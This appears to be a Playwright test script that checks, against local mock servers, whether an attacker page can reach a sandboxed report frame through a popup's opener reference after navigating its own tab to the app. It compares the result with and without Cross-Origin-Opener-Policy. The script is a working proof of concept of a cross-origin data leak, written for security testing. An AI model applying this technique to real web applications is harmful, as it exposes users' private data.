// Variant: the attacker's page in tab T opens popup P, then T navigates to the app. The app has no
// opener (an opener check passes), but P's `opener` follows T to the app. Does P reach the report?
import { chromium } from 'playwright';
import http from 'node:http';
const REPORT = `<script>addEventListener('message', (e) => { if (e.ports[0]) e.ports[0].postMessage({ leaked: 'issues', appHasOpener: !!top.opener }); });<\/script>`;
const appHtml = () => {
  const inner = JSON.stringify(REPORT).replace(/</g, '\\u003c');
  const outer = JSON.stringify(`<script>const f = document.createElement('iframe'); f.sandbox = 'allow-scripts'; f.srcdoc = ${inner}; document.documentElement.append(f);<\/script>`).replace(/</g, '\\u003c');
  return `<script>window.appOpener = !!window.opener; const f = document.createElement('iframe'); f.sandbox = 'allow-scripts'; f.srcdoc = ${outer}; document.documentElement.append(f);</script>`;
};
const servers = [
  http.createServer((q, r) => { r.writeHead(200, { 'Content-Type': 'text/html' }); r.end(appHtml()); }).listen(4621),
  http.createServer((q, r) => { r.writeHead(200, { 'Content-Type': 'text/html', 'Cross-Origin-Opener-Policy': 'same-origin' }); r.end(appHtml()); }).listen(4622),
  http.createServer((q, r) => {
    r.writeHead(200, { 'Content-Type': 'text/html' });
    if (q.url.startsWith('/popup')) return r.end(`<script>window.got = []; setTimeout(() => {
      try { const ch = new MessageChannel(); ch.port1.onmessage = (e) => got.push(e.data); ch.port1.start(); opener.frames[0].frames[0].postMessage('hi', '*', [ch.port2]); } catch (e) { got.push('error: ' + e.message); }
    }, 3000);</script>`);
    const requestedApp = new URL(q.url, 'http://x').searchParams.get('app');
    const allowedApps = new Set(['http://localhost:4621/', 'http://localhost:4622/']);
    const app = allowedApps.has(requestedApp) ? requestedApp : 'http://localhost:4621/';
    r.end(`<script>window.open('/popup'); setTimeout(() => { location = ${JSON.stringify(app)}; }, 300);</script>`);
  }).listen(4623),
];
const b = await chromium.launch({ channel: 'chrome' });
for (const [label, app] of [['app without COOP', 'http://localhost:4621/'], ['app with COOP same-origin', 'http://localhost:4622/']]) {
  const ctx = await b.newContext(); const t = await ctx.newPage();
  const popupPromise = ctx.waitForEvent('page');
  await t.goto(`http://127.0.0.1:4623/?app=${encodeURIComponent(app)}`);
  const p = await popupPromise;
  await t.waitForTimeout(4500);
  console.log(label, '| app sees an opener:', await t.evaluate(() => window.appOpener), '| popup got:', JSON.stringify(await p.evaluate(() => window.got)));
  await ctx.close();
}
await b.close(); servers.forEach((s) => s.close()); process.exit(0);
